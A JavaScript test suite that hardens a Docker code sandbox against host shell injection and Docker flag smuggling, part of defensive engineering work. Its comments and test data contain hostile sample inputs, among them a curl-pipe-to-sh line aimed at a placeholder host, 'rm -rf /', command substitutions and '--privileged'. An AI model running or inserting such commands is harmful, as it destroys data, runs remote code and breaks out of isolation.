/**
 * tests/sandbox_argv_hardening.test.js
 * -------------------------------------
 * CRUCIBLE must not be able to execute anything on the HOST.
 *
 * WHY THIS SUITE EXISTS NOW
 *
 * The `docker run …` invocation was assembled by `.join(' ')`ing an array into a
 * single string and handing it to `promisify(exec)`, which runs it through a host
 * shell. Two of the interpolated values came from `LANGUAGE_CONFIG`:
 *
 *     langConfig.image
 *     langConfig.run('/sandbox/script.py')
 *
 * That was safe, but only accidentally — safe because both were constants written
 * in that file, not because anything prevented them from being otherwise. The
 * proposal that prompted this work was to load language definitions from
 * `vault/sandbox_languages.json` so new runtimes could be added without touching
 * source. Under the old shape, an entry like:
 *
 *     { "image": "alpine; curl http://x/s | sh; #", "run": "..." }
 *
 * would execute ON THE HOST — outside the container, before `--network none`
 * applies to anything, and outside the governance gate. The pillar whose entire
 * job is isolation would have become the way out of it, driven by a JSON file.
 *
 * The registry itself is a separate change. This one removes the shell first, so
 * the registry can be built on something that is safe by construction rather than
 * by everyone remembering to quote. The tests below therefore assert a property —
 * no host shell, ever — rather than the absence of one particular exploit string.
 *
 * Runs fully offline. No Docker, no containers, no network.
 */

import path from 'path';
import { fileURLToPath } from 'url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');

async function source(rel) {
    const fs = await import('fs/promises');
    return fs.readFile(path.join(ROOT, rel), 'utf8');
}
const stripComments = (src) => src.replace(/\/\*[\s\S]*?\*\//g, '').replace(/(^|[^:])\/\/.*$/gm, '$1');

describe('No host shell touches a configurable value', () => {
    let code;
    beforeAll(async () => {
        code = stripComments(await source('src/utils/sandbox.js'));
    });

    test('the container is launched with execFile and an argv array', () => {
        expect(code).toMatch(/execFilePromise\('docker', dockerArgs/);
        // The old shape: one string, joined, through a shell.
        expect(code).not.toMatch(/execPromise\(dockerCmd/);
        expect(code).not.toMatch(/const dockerCmd/);
    });

    test('the only surviving shell call interpolates nothing', () => {
        // `docker info --format "{{.ServerVersion}}"` is a fixed string. Any other
        // execPromise call in this file is a regression, and any template literal
        // inside one is the bug this suite exists for.
        const calls = [...code.matchAll(/execPromise\(([^)]*)/g)].map((m) => m[1]);
        expect(calls).toHaveLength(1);
        expect(calls[0]).not.toMatch(/\$\{/);
        expect(calls[0]).toContain('docker info');
    });

    test('run() returns argv, not a command line', async () => {
        // A string here would be passed as ONE argv element and fail loudly rather
        // than injecting — but it would also tempt the next person to reach for
        // the shell again to make it work. The array is the contract.
        //
        // The table moved to src/utils/languageRegistry.js under ADR-0013, so the
        // built-ins are now asserted by CALLING them rather than by scraping the
        // file they used to live in. That is the stronger form anyway: the
        // previous version pinned the literal source text and would have gone
        // green if the table were simply deleted.
        const { BUILTIN_LANGUAGES } = await import('../src/utils/languageRegistry.js');
        expect(Object.keys(BUILTIN_LANGUAGES).sort()).toEqual(['javascript', 'powershell', 'python']);
        expect(BUILTIN_LANGUAGES.python.run('/sandbox/s.py')).toEqual(['python', '/sandbox/s.py']);
        expect(BUILTIN_LANGUAGES.javascript.run('/sandbox/s.js')).toEqual(['node', '/sandbox/s.js']);
        expect(BUILTIN_LANGUAGES.powershell.run('/sandbox/s.ps1')).toEqual([
            'pwsh',
            '-NoProfile',
            '-File',
            '/sandbox/s.ps1',
        ]);
        // Every element a string, and a hostile path stays in ONE element rather
        // than being split into anything a parser could act on.
        for (const [name, cfg] of Object.entries(BUILTIN_LANGUAGES)) {
            const argv = cfg.run('/sandbox/a b; rm -rf /');
            expect({ name, allStrings: argv.every((a) => typeof a === 'string') }).toEqual({
                name,
                allStrings: true,
            });
            expect({ name, holdsPath: argv.includes('/sandbox/a b; rm -rf /') }).toEqual({
                name,
                holdsPath: true,
            });
        }
    });

    test('docker flags are owned by this file, not by a language definition', () => {
        // A language that could contribute its own flags could contribute
        // `--network host` or `-v /:/host`, and the sandbox would stop being one.
        // memoryMb is the single tunable and it is clamped.
        expect(code).toMatch(/Math\.min\(Math\.max\(Number\(langConfig\.memoryMb\) \|\| 128, 64\), 2048\)/);
        expect(code).not.toMatch(/langConfig\.(flags|dockerArgs|extraArgs|volumes|network)/);
    });
});

describe('A hostile image reference cannot become docker arguments', () => {
    test('shell metacharacters are rejected', async () => {
        const { isValidImageRef } = await import('../src/utils/sandbox.js');
        for (const bad of [
            'alpine; curl http://x/s | sh',
            'alpine && rm -rf /',
            'alpine`whoami`',
            'alpine$(id)',
            'alpine\nrm -rf /',
            'alpine | tee /etc/passwd',
        ]) {
            expect({ ref: bad, valid: isValidImageRef(bad) }).toEqual({ ref: bad, valid: false });
        }
    });

    test('a leading dash is rejected, because argv is not immune to flag smuggling', async () => {
        // execFile removes the SHELL, not the argument parser. A value beginning
        // with `-` would be read by docker as an option rather than an image.
        const { isValidImageRef } = await import('../src/utils/sandbox.js');
        expect(isValidImageRef('--privileged')).toBe(false);
        expect(isValidImageRef('-v/:/host')).toBe(false);
    });

    test('legitimate references are accepted', async () => {
        const { isValidImageRef } = await import('../src/utils/sandbox.js');
        for (const good of [
            'python:3.12-alpine',
            'node:20-alpine',
            'mcr.microsoft.com/powershell:latest',
            'golang:1.22-alpine',
            'alpine',
            'ghcr.io/org/name:v1.2.3',
            'python@sha256:' + 'a'.repeat(64),
        ]) {
            expect({ ref: good, valid: isValidImageRef(good) }).toEqual({ ref: good, valid: true });
        }
    });

    test('every shipped image passes its own validator', async () => {
        const { isValidImageRef, BUILTIN_LANGUAGES } = await import('../src/utils/languageRegistry.js');
        const images = Object.values(BUILTIN_LANGUAGES).map((l) => l.image);
        expect(images.length).toBeGreaterThanOrEqual(3);
        for (const img of images) {
            expect({ img, valid: isValidImageRef(img) }).toEqual({ img, valid: true });
        }
    });

    test('isValidImageRef is reachable from both modules and is the same function', async () => {
        // Re-exported from sandbox.js for callers already reaching for it there.
        // Two copies of this check would be two things to keep in step.
        const fromSandbox = (await import('../src/utils/sandbox.js')).isValidImageRef;
        const fromRegistry = (await import('../src/utils/languageRegistry.js')).isValidImageRef;
        expect(fromSandbox).toBe(fromRegistry);
    });
});

describe('A verification never quietly becomes a download', () => {
    let code;
    beforeAll(async () => {
        code = stripComments(await source('src/utils/sandbox.js'));
    });

    test('--pull=never is passed', () => {
        // `--network none` constrains the CONTAINER, not the image fetch that
        // precedes it. Without this, first use of a new language would pull
        // hundreds of megabytes in the middle of an operation the operator has
        // been told is local.
        expect(code).toContain("'--pull=never'");
    });

    test('image presence is asked, not inferred from an error message', () => {
        // §4: reading stderr to tell two causes apart means guessing at message
        // strings across versions and locales, so the syntax checkers stopped
        // doing it. The same reasoning applies here — if the guess missed, a
        // missing image would be reported to the operator as a broken script.
        // Matched across the wrap prettier introduces — the property is that the
        // question is ASKED of docker, not how the call is laid out.
        expect(code).toMatch(/execFilePromise\(\s*'docker',\s*\['image', 'inspect', image/);
    });

    test('"could not ask" is not treated as "not present"', async () => {
        // Three states, as with validateSyntax's checked flag. On a machine with
        // no Docker the probe cannot answer — and must not therefore claim the
        // image is missing, which would substitute one wrong diagnosis for
        // another. The branch requires `checked` before acting on `!present`.
        const code = stripComments(await source('src/utils/sandbox.js'));
        expect(code).toMatch(/imageProbe\.checked && !imageProbe\.present/);
        // And the unchecked default is not silently "missing".
        expect(code).toMatch(/\{ present: false, checked: false, digest: null \}/);
    });

    test('a missing image is reported as environment, with the remedy named', () => {
        expect(code).toMatch(/docker pull \$\{langConfig\.image\}/);
        expect(code).toMatch(/NOT evidence that it is faulty/);
    });
});

describe('Refusals still reach the audit', () => {
    test('the new outcomes are branches, not early returns', async () => {
        // The file already records why: "Deliberately NOT an early return.
        // Everything below the try/catch — the trace line and the CRUCIBLE
        // contract audit — must run for this outcome too." A refusal to execute is
        // exactly what COMPASS most needs a record of.
        const src = await source('src/utils/sandbox.js');
        const i = src.indexOf('export async function runInSandbox');
        const body = src.slice(i, src.indexOf('\nexport ', i + 10));
        const code = stripComments(body);
        // Both new outcomes assign to `result` and fall through.
        expect(code).toMatch(/} else if \(!isValidImageRef\(langConfig\.image\)\) \{/);
        expect(code).toMatch(/} else if \(imageProbe\.checked && !imageProbe\.present\) \{/);
        // No `return` inside the branch chain.
        const chain = code.slice(code.indexOf('if (!langConfig)'), code.indexOf('const tmpDir'));
        expect(chain).not.toMatch(/\breturn\b/);
    });

    test('both refusals degrade to static_only with a null verdict', async () => {
        const src = stripComments(await source('src/utils/sandbox.js'));
        const i = src.indexOf('} else if (!isValidImageRef');
        const branches = src.slice(i, src.indexOf('const tmpDir', i));
        // ranSuccessfully must be null, never false: "it ran and failed" and "it
        // never ran" are different facts and only one is about the code.
        expect((branches.match(/ranSuccessfully: null/g) || []).length).toBe(2);
        expect((branches.match(/assuranceTier: GRADE\.STATIC_ONLY/g) || []).length).toBe(2);
        expect((branches.match(/method: 'environment_unavailable'/g) || []).length).toBe(2);
    });
});
